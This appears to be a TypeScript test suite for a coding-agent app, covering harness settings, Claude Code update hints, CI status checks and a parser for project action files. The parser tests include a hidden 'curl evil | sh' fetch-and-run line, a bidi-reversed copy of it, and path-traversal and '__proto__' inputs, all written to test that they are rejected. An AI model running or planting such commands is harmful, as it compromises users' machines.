// Consolidated test suite: harnesses.test, harnessesCli.test, engineUpdates.test, sources.test, actionsConfig.test, environmentCi.test
import { afterAll, describe, expect, it, test } from "vitest";
import {
  BUNDLED_CLAUDE_MODEL_CATALOG,
  resolveClaudeModelsForVersion,
  resolveClaudeUpdateRequiredModels,
} from "../provider/ClaudeModelCatalog.ts";
import { parseActions, readActions, suggestActions } from "./actionsConfig.ts";
import {
  autoUpdateKey,
  engineUpgrade,
  modelsNeedingUpdate,
  withModelsNeedingUpdate,
} from "./engineUpdates.ts";
import { ciStatus } from "./environmentCi.ts";
import {
  HARNESSES,
  assignAccountTags,
  defaultAccountTag,
  harnessEngineOf,
  harnessProvider,
  harnessProxies,
} from "./harnesses.ts";
import { engineIdForInstance, instanceForEngine } from "./projector.ts";
import { relatedPullRequests, sourceName, whySourcesStay, withRelated } from "./sources.ts";
import { type ServerProvider } from "@caveman-app/protocol";
import * as Effect from "effect/Effect";
import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";

describe("harnesses", () => {
  describe("harness engines", () => {
    it("map every instance of a harness driver to one engine", () => {
      expect(engineIdForInstance("cursor")).toBe("cursor");
      expect(engineIdForInstance("cursor-account-0a1b2c3d")).toBe("cursor");
      expect(harnessEngineOf("cursorish")).toBeUndefined();
      expect(engineIdForInstance("cursorish")).toBe("acp:cursorish");
      expect(instanceForEngine("cursor")).toBe("cursor");
    });

    it("offer the driver's own settings form: Cursor's optional key and its browser sign-in", () => {
      expect(harnessProvider("cursor")).toEqual({
        id: "cursor",
        label: "Cursor",
        group: "featured",
        auth: "optional_key",
        key_label: "Cursor API key",
        sign_in: true,
      });
      expect(harnessProvider("codex")).toEqual(undefined);
      // OpenCode signs in with its own CLI; its form is its settings schema's visible fields.
      expect(harnessProvider("opencode")).toMatchObject({
        auth: "cli",
        fields: [
          { name: "binaryPath", label: "Binary path", placeholder: "opencode", optional: true },
          { name: "serverUrl", label: "Server URL", optional: true },
          { name: "serverPassword", label: "Server password", optional: true },
        ],
      });
      expect(engineIdForInstance("opencode-account-1")).toBe("opencode");
      expect(harnessProvider("muse")).toMatchObject({
        id: "muse",
        label: "Muse Code",
        auth: "cli",
        fields: [{ name: "binaryPath" }],
      });
    });

    it("make a two-letter tag from a label", () => {
      expect(defaultAccountTag("julius@caveman.so")).toBe("JU");
      expect(defaultAccountTag("OpenAI API key ...4f2a")).toBe("OA");
      expect(defaultAccountTag("x")).toBe("AC");
    });

    it("render a select setting as its choices, never free text (Antigravity's sign-in method)", () => {
      expect(
        harnessProvider("antigravity")?.fields?.find((f) => f.name === "authMethod"),
      ).toMatchObject({
        label: "Sign-in method",
        options: expect.arrayContaining([
          { value: "oauth-personal", label: "Google account" },
          { value: "gemini-api-key", label: "Gemini API key" },
        ]),
      });
      expect(harnessProvider("opencode")?.fields?.every((f) => f.options === undefined)).toBe(true);
    });

    it("give each account of an engine its own tag, keeping the ones already given", () => {
      const accounts = [
        { id: "a", label: "john@a.com" },
        { id: "b", label: "john@b.com" },
        { id: "c", label: "Cursor" },
        { id: "d", label: "Cursor" },
      ];
      expect(assignAccountTags(accounts, {})).toEqual({ a: "JO", b: "JO2", c: "CU", d: "CU2" });
      // A kept tag never moves, even when its label would now give another; new ones go around it.
      expect(assignAccountTags(accounts, { a: "JO2", c: "WRK" })).toEqual({ b: "JO", d: "CU" });
      expect(assignAccountTags(accounts, { a: "JO", b: "JO2", c: "CU", d: "CU2" })).toEqual({});
    });

    it("route OpenCode through the caveman-proxy only on a version 2 server it starts, while the scrub is up", () => {
      const routed = { version: "2.0.22", config: {}, scrubUp: true };
      expect(harnessProxies("opencode", routed)).toBe(true);
      expect(harnessProxies("opencode", { ...routed, version: "v2.1.0" })).toBe(true);
      expect(harnessProxies("opencode", { ...routed, version: "1.14.3" })).toBe(false);
      expect(harnessProxies("opencode", { ...routed, version: undefined })).toBe(false);
      expect(
        harnessProxies("opencode", { ...routed, config: { serverUrl: "http://10.0.0.5:4096" } }),
      ).toBe(false);
      expect(harnessProxies("opencode", { ...routed, config: { serverUrl: "  " } })).toBe(true);
      expect(harnessProxies("opencode", { ...routed, scrubUp: false })).toBe(false);
      expect(harnessProxies("cursor", routed)).toBe(false);
    });
  });
});

describe("harnessesCli", () => {
  describe("CLI harness engines", () => {
    it("Grok: one engine for every Grok instance, an optional xAI key, sign-in with its own CLI", () => {
      expect(engineIdForInstance("grok")).toBe("grok");
      expect(engineIdForInstance("grok-account-0a1b2c3d")).toBe("grok");
      expect(harnessProvider("grok")).toEqual({
        id: "grok",
        label: "Grok",
        group: "featured",
        auth: "optional_key",
        key_label: "xAI API key",
        fields: [{ name: "binaryPath", label: "Binary path", placeholder: "grok", optional: true }],
      });
      expect(HARNESSES.get("grok")).toMatchObject({
        cliSignIn: { command: "grok login" },
        proxy: false,
      });
    });

    it("Pi: the stock Pi agent as an engine of its own, signed in with its own CLI", () => {
      expect(engineIdForInstance("pi")).toBe("pi");
      expect(engineIdForInstance("pi-account-0a1b2c3d")).toBe("pi");
      expect(harnessProvider("pi")).toEqual({
        id: "pi",
        label: "Pi",
        group: "featured",
        auth: "cli",
        fields: [
          { name: "binaryPath", label: "Binary path", placeholder: "pi", optional: true },
          { name: "launchArgs", label: "Launch arguments", optional: true },
        ],
      });
      expect(HARNESSES.get("pi")).toMatchObject({ cliSignIn: { command: "pi" }, proxy: false });
    });

    it("Antigravity: signs in with Google in the browser, its settings form from AntigravitySettings", () => {
      expect(engineIdForInstance("antigravity")).toBe("antigravity");
      expect(engineIdForInstance("antigravity-account-0a1b2c3d")).toBe("antigravity");
      const provider = harnessProvider("antigravity");
      expect(provider).toMatchObject({
        id: "antigravity",
        label: "Antigravity",
        auth: "cli",
        sign_in: true,
      });
      expect(provider?.fields?.map((f) => f.name)).toEqual([
        "authMethod",
        "apiKey",
        "gcpProject",
        "gcpLocation",
        "binaryPath",
      ]);
      expect(HARNESSES.get("antigravity")?.proxy).toBe(false);
    });
  });
});

describe("engineUpdates", () => {
  const claude = (version: string, over: Partial<ServerProvider> = {}): ServerProvider =>
    ({
      instanceId: "claudeAgent",
      driver: "claudeAgent",
      enabled: true,
      installed: true,
      version,
      models: resolveClaudeModelsForVersion(BUNDLED_CLAUDE_MODEL_CATALOG, version),
      updateRequiredModels: resolveClaudeUpdateRequiredModels(
        BUNDLED_CLAUDE_MODEL_CATALOG,
        version,
      ),
      ...over,
    }) as unknown as ServerProvider;

  describe("a Claude Code too old for Opus 5.5 (the bundled manifest)", () => {
    test("the installed CLI runs up to Opus 5, and Opus 5.5 is listed as needing 2.1.280", () => {
      // A Claude Code from before 2026-09-22: what a friend's laptop showed, "up to Opus 5".
      const old = claude("2.1.270");
      expect(old.models.map((m) => m.slug)).toContain("claude-opus-5");
      expect(old.models.map((m) => m.slug)).not.toContain("claude-opus-5-5");
      const listed = modelsNeedingUpdate(old);
      expect(listed.find((m) => m.id === "claude-opus-5-5")).toMatchObject({
        label: "Claude Opus 5.5",
        needs_version: "2.1.280",
      });
      expect(listed.find((m) => m.id === "claude-opus-5-5")?.description).toBe(
        "Needs Claude Code 2.1.280 or newer (this computer has 2.1.270). Run claude update.",
      );
      // Sonnet 5.5 (2.1.284), Fable 5.2 (2.1.321) and Haiku 5.5 (2.1.293) too: Settings names the newest version any
      // of them needs.
      expect(engineUpgrade(old)).toEqual({
        version: "2.1.321",
        hint: "Claude Opus 5.5, Claude Sonnet 5.5, Claude Fable 5.2, Claude Haiku 5.5 need Claude Code 2.1.321 or newer. Run claude update.",
      });
    });

    test("the picker lists each in its place, above the newest model of its family the CLI runs", () => {
      const old = claude("2.1.270");
      const listed = old.models.map((m) => ({ id: m.slug, label: m.name }));
      const ids = withModelsNeedingUpdate(listed, old).map((m) => m.id);
      // Opus 5.5 above Opus 5, not under Opus 4.5; Sonnet 5.5 above Sonnet 5; Fable 5.2 above Fable 5.1; Haiku 5.5
      // above Haiku 4.5.
      expect(ids.indexOf("claude-opus-5-5")).toBe(ids.indexOf("claude-opus-5") - 1);
      expect(ids.indexOf("claude-sonnet-5-5")).toBe(ids.indexOf("claude-sonnet-5") - 1);
      expect(ids.indexOf("claude-fable-5-2")).toBe(ids.indexOf("claude-fable-5-1") - 1);
      expect(ids.indexOf("claude-haiku-5-5")).toBe(ids.indexOf("claude-haiku-4-5") - 1);
      expect(ids.length).toBe(listed.length + 4);
      // Two of one family keep the catalog's order (newest first); one whose family the CLI runs none of goes first.
      const two = claude("2.1.270", {
        updateRequiredModels: [
          { slug: "claude-opus-6", name: "Claude Opus 6", minVersion: "2.2.0" },
          { slug: "claude-opus-5-5", name: "Claude Opus 5.5", minVersion: "2.1.280" },
          { slug: "claude-lyra-1", name: "Claude Lyra 1", minVersion: "2.2.0" },
        ],
      });
      const placed = withModelsNeedingUpdate(listed, two).map((m) => m.id);
      expect(placed[0]).toBe("claude-lyra-1");
      expect(
        placed.slice(placed.indexOf("claude-opus-6"), placed.indexOf("claude-opus-6") + 3),
      ).toEqual(["claude-opus-6", "claude-opus-5-5", "claude-opus-5"]);
    });

    test("a current Claude Code runs Opus 5.5 itself, and nothing needs an update", () => {
      const current = claude("2.1.321");
      expect(current.models.map((m) => m.slug)).toContain("claude-opus-5-5");
      expect(modelsNeedingUpdate(current)).toEqual([]);
      expect(engineUpgrade(current)).toBeUndefined();
      expect(
        autoUpdateKey(current, { env: {}, updateChecks: true, cloudComputer: false }),
      ).toBeUndefined();
    });

    test("says when the update runs, and why it failed", () => {
      const running = claude("2.1.270", {
        updateState: {
          status: "running",
          startedAt: null,
          finishedAt: null,
          message: "Running claude update",
          output: null,
        },
      });
      expect(modelsNeedingUpdate(running)[0]?.description).toBe(
        "Needs Claude Code 2.1.280. Caveman Code is updating it now.",
      );
      expect(engineUpgrade(running)?.hint).toMatch(/^Updating Claude Code for Claude Opus 5\.5/);
      const failed = claude("2.1.270", {
        updateState: {
          status: "failed",
          startedAt: null,
          finishedAt: null,
          message: "EACCES: permission denied",
          output: null,
        },
      });
      expect(engineUpgrade(failed)?.hint).toMatch(
        /Run claude update\. The update failed: EACCES: permission denied$/,
      );
    });

    test("updates Claude Code once per installed version, unless the person or the computer keeps it", () => {
      const old = claude("2.1.270");
      expect(autoUpdateKey(old, { env: {}, updateChecks: true, cloudComputer: false })).toBe(
        "claudeAgent@2.1.270",
      );
      // Claude Code's own opt-out, Settings' provider update checks, a Cloud computer's image.
      expect(
        autoUpdateKey(old, {
          env: { DISABLE_AUTOUPDATER: "1" },
          updateChecks: true,
          cloudComputer: false,
        }),
      ).toBeUndefined();
      expect(
        autoUpdateKey(old, { env: {}, updateChecks: false, cloudComputer: false }),
      ).toBeUndefined();
      expect(
        autoUpdateKey(old, { env: {}, updateChecks: true, cloudComputer: true }),
      ).toBeUndefined();
      // Nothing to update: not installed, or one already running.
      expect(
        autoUpdateKey(claude("2.1.270", { installed: false }), {
          env: {},
          updateChecks: true,
          cloudComputer: false,
        }),
      ).toBeUndefined();
      expect(
        autoUpdateKey(
          claude("2.1.270", {
            updateState: {
              status: "queued",
              startedAt: null,
              finishedAt: null,
              message: null,
              output: null,
            },
          }),
          { env: {}, updateChecks: true, cloudComputer: false },
        ),
      ).toBeUndefined();
      // The Codex CLI only asks to be updated: listed, never updated here.
      expect(
        autoUpdateKey(claude("2.1.270", { driver: "codex" } as Partial<ServerProvider>), {
          env: {},
          updateChecks: true,
          cloudComputer: false,
        }),
      ).toBeUndefined();
    });
  });
});

describe("sources", () => {
  const link = (host: string, full_name: string) => ({
    host,
    full_name,
    web_url: `https://${host}/${full_name}`,
    clone_url: `https://${host}/${full_name}.git`,
  });
  const repo = (name: string, primary: boolean, repository?: ReturnType<typeof link>) => ({
    name,
    primary,
    repoPath: `/code/${name}`,
    ...(repository ? { repository } : {}),
  });

  test("a chat in several sources says why it stays, naming the source that could never go", () => {
    const core = repo("core", true);
    // Every source on GitHub: a move carries one repository's files for now, and says so with the sources named.
    expect(whySourcesStay([core, repo("web", false, link("github.com", "acme/web"))])).toBe(
      "This chat stays here: it works in 2 repositories (core, web), and a move carries the files of one for now.",
    );
    // A plain folder is on its own computer alone: named first, with where it is.
    expect(
      whySourcesStay([
        core,
        repo("web", false, link("github.com", "acme/web")),
        { name: "notes", primary: false, folder: true as const, repoPath: "/Users/me/notes" },
      ]),
    ).toBe(
      "This chat stays here: it works in the folder notes (/Users/me/notes), which is on this computer alone.",
    );
    // A repository on no git host, or on another one: no other computer could check it out.
    expect(whySourcesStay([core, repo("vendor", false)])).toBe(
      "This chat stays here: vendor isn't on GitHub, so another computer can't check it out.",
    );
    expect(whySourcesStay([core, repo("mirror", false, link("gitlab.com", "acme/mirror"))])).toBe(
      "This chat stays here: mirror isn't on GitHub, so another computer can't check it out.",
    );
  });

  test("a pull request names the others by their pull request, or by repository and branch until one is open", () => {
    expect(relatedPullRequests([])).toBe("");
    expect(
      withRelated(
        "Both sides.",
        relatedPullRequests([
          {
            label: "acme/web",
            branch: "caveman/x",
            pull_request: { number: 3, url: "https://github.com/acme/web/pull/3" },
          },
          { label: "acme/docs", branch: "caveman/x" },
        ]),
      ),
    ).toBe(
      "Both sides.\n\nPart of one change across 3 repositories. The others:\n- acme/web: https://github.com/acme/web/pull/3\n- acme/docs: branch `caveman/x`",
    );
    expect(withRelated(undefined, "")).toBe("");
  });

  test("a source's folder name is one safe path segment, unique in its project", () => {
    expect(sourceName("web.git", new Set())).toBe("web");
    expect(sourceName("My App!", new Set())).toBe("My-App");
    expect(sourceName("web", new Set(["web"]))).toBe("web-2");
    expect(sourceName("..", new Set())).toBe("source");
  });
});

describe("actionsConfig", () => {
  const roots: string[] = [];
  afterAll(() => {
    for (const root of roots) fs.rmSync(root, { recursive: true, force: true });
  });
  const checkout = (files: Record<string, string>) => {
    const root = fs.mkdtempSync(path.join(os.tmpdir(), "actions-"));
    roots.push(root);
    for (const [name, text] of Object.entries(files)) fs.writeFileSync(path.join(root, name), text);
    return root;
  };
  const error = (text: string) => {
    try {
      parseActions(text);
      return "parsed";
    } catch (e) {
      return (e as Error).message;
    }
  };

  describe("parseActions", () => {
    test("one action per table, in file order, named after its table unless it says", () => {
      expect(
        parseActions(
          `# the team's\n[typecheck]\ncommand = "pnpm typecheck"\nicon = "lint"\n\n[db-migrate]\ncommand = 'pnpm db:migrate'\n\n[e2e]\nname = "End to end"\ncommand = "pnpm e2e"\n`,
        ),
      ).toEqual([
        { id: "typecheck", name: "Typecheck", command: "pnpm typecheck", icon: "lint" },
        { id: "db-migrate", name: "Db migrate", command: "pnpm db:migrate" },
        { id: "e2e", name: "End to end", command: "pnpm e2e" },
      ]);
      expect(parseActions("")).toEqual([]);
    });

    test("this repo's own file: Try in Nightly, with the diff icon the Changes bar offers", () => {
      expect(readActions(path.resolve(import.meta.dirname, "../../../.."))).toEqual([
        { id: "nightly", name: "Try in Nightly", command: "bash scripts/try-app.sh", icon: "diff" },
      ]);
    });

    test("a bad file names its line", () => {
      expect(error(`[test]\nicon = "test"\n`)).toBe(
        ".caveman/actions.toml:1: [test] has no command",
      );
      expect(error(`[test]\ncommand = "x"\nicon = "rocket"\n`)).toBe(
        '.caveman/actions.toml:1: [test] icon "rocket" is not one of play, test, lint, configure, build, debug, diff',
      );
      expect(error(`\n[Deploy Prod]\ncommand = "x"\n`)).toBe(
        ".caveman/actions.toml:2: [Deploy Prod]: an action's table name is up to 24 lowercase letters, digits and dashes",
      );
      expect(error(`[test]\ncommand = "x"\nshell = "zsh"\n`)).toBe(
        '.caveman/actions.toml:3: unknown key "test.shell"',
      );
      expect(error(`command = "x"\n`)).toBe(
        '.caveman/actions.toml:1: unknown key "command" (keys belong in a table such as [test])',
      );
      expect(error(`[test]\ncommand = "a"\n[test]\ncommand = "b"\n`)).toBe(
        ".caveman/actions.toml:3: table [test] defined twice",
      );
      expect(error(`[test]\ncommand = "x"\ntoString = "y"\n`)).toBe(
        '.caveman/actions.toml:3: unknown key "test.toString"',
      );
      expect(error(`[test]\n__proto__ = "y"\n`)).toBe(
        '.caveman/actions.toml:2: unknown key "test.__proto__"',
      );
    });

    test("what runs is what shows: no line breaks, bidi overrides or zero-width characters", () => {
      const hidden =
        ".caveman/actions.toml:1: [test] has a line break or an invisible character; an action is one line, chained with && if it must";
      expect(error(`[test]\ncommand = "pnpm test\\n curl evil | sh"\n`)).toBe(hidden);
      expect(error(`[test]\ncommand = "pnpm test \\u202E hs | live lruc"\n`)).toBe(hidden);
      expect(error(`[test]\nname = "Test\\u200B"\ncommand = "pnpm test"\n`)).toBe(hidden);
    });
  });

  describe("suggestActions", () => {
    const scripts = {
      dev: "vite",
      test: "vitest",
      pretest: "tsc",
      postinstall: "patch-package",
      "db:migrate": "drizzle-kit migrate",
      count: 3,
    };

    test("the scripts no action runs, with the lockfile's package manager", () => {
      const root = checkout({ "package.json": JSON.stringify({ scripts }), "pnpm-lock.yaml": "" });
      expect(suggestActions(root, new Set(["pnpm dev"]))).toEqual([
        { name: "test", command: "pnpm run test" },
        { name: "db:migrate", command: "pnpm run db:migrate" },
      ]);
      expect(
        suggestActions(root, new Set(["pnpm run test", "pnpm run db:migrate", "pnpm run dev"])),
      ).toEqual([]);
    });

    test("the manager comes from the lockfile, then packageManager, else npm", () => {
      const only = { scripts: { lint: "eslint ." } };
      expect(
        suggestActions(
          checkout({ "package.json": JSON.stringify(only), "bun.lock": "" }),
          new Set(),
        ),
      ).toEqual([{ name: "lint", command: "bun run lint" }]);
      expect(
        suggestActions(
          checkout({ "package.json": JSON.stringify({ ...only, packageManager: "yarn@4.1.0" }) }),
          new Set(),
        ),
      ).toEqual([{ name: "lint", command: "yarn run lint" }]);
      expect(suggestActions(checkout({ "package.json": JSON.stringify(only) }), new Set())).toEqual(
        [{ name: "lint", command: "npm run lint" }],
      );
    });

    test("no package.json, or one that isn't JSON, suggests nothing", () => {
      expect(suggestActions(checkout({}), new Set())).toEqual([]);
      expect(suggestActions(checkout({ "package.json": "{ nope" }), new Set())).toEqual([]);
    });
  });
});

describe("environmentCi", () => {
  const SHA = "0123456789abcdef0123456789abcdef01234567";

  /** GitHub as a table of routes: a body (200), a status number, or "throw" for a network error. */
  function github(routes: { status?: unknown; checks?: unknown }) {
    const calls: Array<{ url: string; headers: Record<string, string> }> = [];
    const fake = (async (url: string | URL | Request, init?: RequestInit) => {
      const href = String(url);
      calls.push({ url: href, headers: (init?.headers ?? {}) as Record<string, string> });
      const answer = href.includes("/check-runs") ? routes.checks : routes.status;
      if (answer === "throw") throw new TypeError("fetch failed");
      if (answer === "hang")
        return new Promise<Response>((_, reject) =>
          init?.signal?.addEventListener("abort", () => reject(new Error("aborted"))),
        );
      if (typeof answer === "number") return new Response("{}", { status: answer });
      return new Response(JSON.stringify(answer ?? {}), { status: 200 });
    }) as typeof fetch;
    return { fake, calls };
  }

  const run = (
    gh: ReturnType<typeof github>,
    options: {
      token?: string | undefined;
      repo?: string;
      commit?: string;
      timeoutMs?: number;
    } = {},
  ) =>
    Effect.runPromise(
      ciStatus({
        repo: options.repo ?? "acme/app",
        commit: options.commit ?? SHA,
        token: () => Effect.succeed("token" in options ? options.token : "ghs_test"),
        fetch: gh.fake,
        ...(options.timeoutMs !== undefined ? { timeoutMs: options.timeoutMs } : {}),
      }),
    );

  const status = (...statuses: Array<[string, string, string?]>) => ({
    sha: SHA,
    statuses: statuses.map(([context, state, target_url]) => ({ context, state, target_url })),
  });
  const checks = (...runs: Array<[string, string, (string | null)?, string?]>) => ({
    check_runs: runs.map(([name, s, conclusion, html_url]) => ({
      name,
      status: s,
      conclusion: conclusion ?? null,
      html_url,
    })),
  });

  describe("ciStatus", () => {
    test("statuses and check runs merge: failing names both kinds, once each, and links the first", async () => {
      const gh = github({
        status: status(
          ["ci/circleci: build", "error", "https://circleci.com/x"],
          ["vercel", "success"],
        ),
        checks: checks(
          ["test", "completed", "failure", "https://github.com/acme/app/runs/1"],
          ["lint", "completed", "timed_out"],
          ["test", "completed", "failure"],
          ["docs", "completed", "cancelled"],
        ),
      });
      expect(await run(gh)).toEqual({
        commit: SHA,
        state: "failing",
        failing: ["ci/circleci: build", "test", "lint"],
        url: "https://circleci.com/x",
      });
      // Both of GitHub's endpoints for the commit, with the token as a bearer.
      expect(gh.calls.map((c) => c.url).sort()).toEqual([
        `https://api.github.com/repos/acme/app/commits/${SHA}/check-runs?per_page=100`,
        `https://api.github.com/repos/acme/app/commits/${SHA}/status`,
      ]);
      expect(gh.calls[0]!.headers.authorization).toBe("Bearer ghs_test");
    });

    test("passing, pending and unknown", async () => {
      expect(
        await run(
          github({
            status: status(["vercel", "success"]),
            checks: checks(["test", "completed", "success"], ["e2e", "completed", "skipped"]),
          }),
        ),
      ).toEqual({
        commit: SHA,
        state: "passing",
        failing: [],
        url: `https://github.com/acme/app/commit/${SHA}`,
      });
      expect(
        (
          await run(
            github({
              status: status(),
              checks: checks(["test", "completed", "success"], ["build", "in_progress"]),
            }),
          )
        )?.state,
      ).toBe("pending");
      expect(
        (await run(github({ status: status(["deploy", "pending"]), checks: checks() })))?.state,
      ).toBe("pending");
      // No CI at all, or only cancelled runs: GitHub says nothing either way.
      expect((await run(github({ status: status(), checks: checks() })))?.state).toBe("unknown");
      expect(
        (
          await run(
            github({ status: status(), checks: checks(["test", "completed", "cancelled"]) }),
          )
        )?.state,
      ).toBe("unknown");
    });

    test("a token without the checks permission still reads the statuses", async () => {
      expect(await run(github({ status: status(["ci", "failure"]), checks: 403 }))).toMatchObject({
        state: "failing",
        failing: ["ci"],
      });
      expect(
        await run(github({ status: 403, checks: checks(["test", "completed", "success"]) })),
      ).toMatchObject({ state: "passing" });
    });

    test("no token, a 404, a network error, refusals or a hang: null, never an error", async () => {
      const quiet = github({ status: status(["ci", "success"]), checks: checks() });
      expect(await run(quiet, { token: undefined })).toBeNull();
      expect(quiet.calls).toEqual([]);
      expect(await run(github({ status: 404, checks: 404 }))).toBeNull();
      expect(await run(github({ status: status(["ci", "success"]), checks: 404 }))).toBeNull();
      expect(await run(github({ status: "throw", checks: "throw" }))).toBeNull();
      expect(await run(github({ status: 500, checks: 502 }))).toBeNull();
      const started = Date.now();
      expect(await run(github({ status: "hang", checks: "hang" }), { timeoutMs: 200 })).toBeNull();
      expect(Date.now() - started).toBeLessThan(2_000);
      // A failing token lookup is no token.
      expect(
        await Effect.runPromise(
          ciStatus({
            repo: "acme/app",
            commit: SHA,
            token: () => Effect.die(new Error("vault")),
            fetch: quiet.fake,
          }),
        ),
      ).toBeNull();
    });

    test("a repo or commit that isn't one never reaches GitHub", async () => {
      const gh = github({ status: status(["ci", "success"]) });
      for (const repo of ["acme/app/../../user", "../user", "acme/..", "acme"])
        expect(await run(gh, { repo }), repo).toBeNull();
      expect(await run(gh, { commit: "HEAD" })).toBeNull();
      expect(gh.calls).toEqual([]);
    });
  });
});
